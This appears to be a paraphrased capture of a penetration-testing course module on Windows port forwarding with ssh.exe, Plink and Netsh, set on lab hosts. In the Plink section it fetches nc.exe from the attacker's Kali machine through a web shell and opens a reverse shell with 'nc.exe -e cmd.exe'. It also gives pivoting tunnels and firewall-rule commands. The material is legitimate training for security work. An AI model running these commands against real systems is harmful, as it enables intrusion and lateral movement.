# Module 19.4 Port forwarding with Windows tools: source capture (OffSec portal, paraphrased)

Next on the portal: 19.5 Wrapping up.

## 19.4 intro
Objectives: use ssh.exe and Plink to create port forwards on Windows; understand port forwarding with Netsh.
Earlier sections used Linux tools. Large networks often have Windows hosts that also need port forwarding. Several Windows ways exist; three are covered.

## 19.4.1 ssh.exe
- OpenSSH client bundled by default since Windows 1803 (April 2018 Update); Feature-on-Demand since 1709. Binaries (`ssh.exe`, `scp.exe`, `sftp.exe`, other `ssh-*`) live in `%systemdrive%\Windows\System32\OpenSSH`.
- A Windows-compiled client can connect to any SSH server, given credentials.
- Bundled OpenSSH is newer than 7.6, so remote dynamic port forwarding works.
- Scenario: remote dynamic forward from MULTISERVER03 (Windows) back to Kali. Only RDP is open on MULTISERVER03; we can RDP in but cannot bind other ports on the WAN interface. Goal: reach PostgreSQL on PGDATABASE01.
- Steps/commands:
  - Kali: `sudo systemctl start ssh`
  - Kali: `xfreerdp /u:rdp_admin /p:P@ssw0rd! /v:192.168.50.64`
  - In RDP cmd: `where ssh` → `C:\Windows\System32\OpenSSH\ssh.exe`; `ssh.exe -V` → OpenSSH_for_Windows_8.1p1
  - Windows: `ssh -N -R 9998 kali@192.168.118.4`
  - Kali: `ss -ntplu` shows 127.0.0.1:9998
  - Kali `/etc/proxychains4.conf`: `socks5 127.0.0.1 9998`
  - Kali: `proxychains psql -h 10.4.50.215 -U postgres` (postgres password `D@t4basePassw0rd!`)
- Closing note: parity with Linux tunneling workflows; depends on OS version and whether admins removed/restricted the binaries; best when RDP access exists and OpenSSH is installed.
- Lab: log in to MULTISERVER03 as rdp_admin, enumerate available techniques, use Windows OpenSSH to create a forward that reaches port 4141 on PGDATABASE01 from Kali, then run the `ssh_exe_exercise_client` binary through it to get a flag.

## 19.4.2 Plink
- Admins may remove OpenSSH. Before OpenSSH was common, admins used PuTTY and its CLI-only counterpart Plink.
- Popular admin tools are rarely flagged by traditional AV, so relatively covert.
- Plink chosen because assessments usually give a shell, not GUI. Plink has most OpenSSH client features, except remote dynamic port forwarding.
- [Info] Many third-party Windows SSH clients offer port forwarding; Plink is common, lightweight, command-line designed.
- Revised scenario: MULTISERVER03 exposes a web app on TCP 80 only; firewall blocks other inbound, so RDP unavailable; OpenSSH removed. Compromise via web app, web shell at `/umbraco/forms.aspx` (runs as `iis apppool\defaultapppool`). Option: remote forward with Plink to reach MULTISERVER03's RDP.
- Steps:
  - Kali: `sudo systemctl start apache2`; `sudo cp /usr/share/windows-resources/binaries/nc.exe /var/www/html/`
  - Web shell: `powershell wget -Uri http://192.168.118.4/nc.exe -OutFile C:\Windows\Temp\nc.exe`
  - Kali: `nc -nvlp 4446`
  - Web shell: `C:\Windows\Temp\nc.exe -e cmd.exe 192.168.118.4 4446` → reverse shell
  - Kali: `sudo cp /usr/share/windows-resources/binaries/plink.exe /var/www/html/`
  - Reverse shell: `powershell wget -Uri http://192.168.118.4/plink.exe -OutFile C:\Windows\Temp\plink.exe`
  - Reverse forward: `plink.exe -ssh -l kali -pw <password> -R 127.0.0.1:9833:127.0.0.1:3389 192.168.118.4`. Syntax close to OpenSSH `-R`: socket opened on Kali SSH server, then target RDP on MULTISERVER03 loopback.
  - [Warning] Password on the command line might be logged somewhere undesirable; consider a port-forwarding-only user on Kali.
  - Host-key cache prompt appears.
  - [Info] In very limited non-TTY shells you cannot answer it; automate with `cmd.exe /c echo y | .\plink.exe -ssh ...`
  - Kali: `ss -ntplu` shows 127.0.0.1:9833
  - Kali: `xfreerdp /u:rdp_admin /p:P@ssw0rd! /v:127.0.0.1:9833` (custom RDP port appended as `:9833`)
- Closing: lightweight alternative when no GUI or OpenSSH removed; standalone exe suits shell-only + upload; lacks remote dynamic; may expose credentials on the command line.
- Lab: follow steps to get RDP to MULTISERVER03; flag in flag.txt on rdp_admin's desktop.

## 19.4.3 Netsh
- Native Windows port forward via Netsh (Network Shell), `portproxy` subcontext of `interface`. Needs admin privileges.
- Scenario: MULTISERVER03 serves web app on 80; CONFLUENCE01 no longer on WAN. Firewall on MULTISERVER03 also allows inbound 3389, so direct RDP. Goal: SSH from Kali to PGDATABASE01 through a forward on MULTISERVER03 listening on the WAN interface.
- [Info] portproxy needs admin; account for UAC. Here the RDP shell is admin, so UAC is not a concern.
- Commands:
  - `netsh interface portproxy add v4tov4 listenport=2222 listenaddress=192.168.50.64 connectport=22 connectaddress=10.4.50.215` (no output)
  - Verify: `netstat -anp TCP | find "2222"`; `netsh interface portproxy show all`
  - Kali: `sudo nmap -sS 192.168.50.64 -Pn -n -p2222` → filtered (Windows Firewall blocks inbound)
  - [Caution] Remember to plug the hole when finished.
  - `netsh advfirewall firewall add rule name="port_forward_ssh_2222" protocol=TCP dir=in localip=192.168.50.64 localport=2222 action=allow` → Ok. Use a memorable name to delete later.
  - Kali nmap again → open
  - Kali: `ssh database_admin@192.168.50.64 -p2222` → PGDATABASE01
  - [Info] Delete the firewall rule when done.
  - Cleanup: `netsh advfirewall firewall delete rule name="port_forward_ssh_2222"`; `netsh interface portproxy del v4tov4 listenport=2222 listenaddress=192.168.50.64` (no output on success)
- [Info] Most Windows Firewall commands have PowerShell equivalents (`New-NetFirewallRule`, `Disable-NetFirewallRule`), but `netsh interface portproxy` does not.
- Closing: native, no external dependencies; needs admin; leaves configuration and firewall artifacts, less ideal for stealth unless cleaned up.
- [Tip] Reflect on which tool fits constraints: GUI or shell, Windows or *NIX, native or portable.
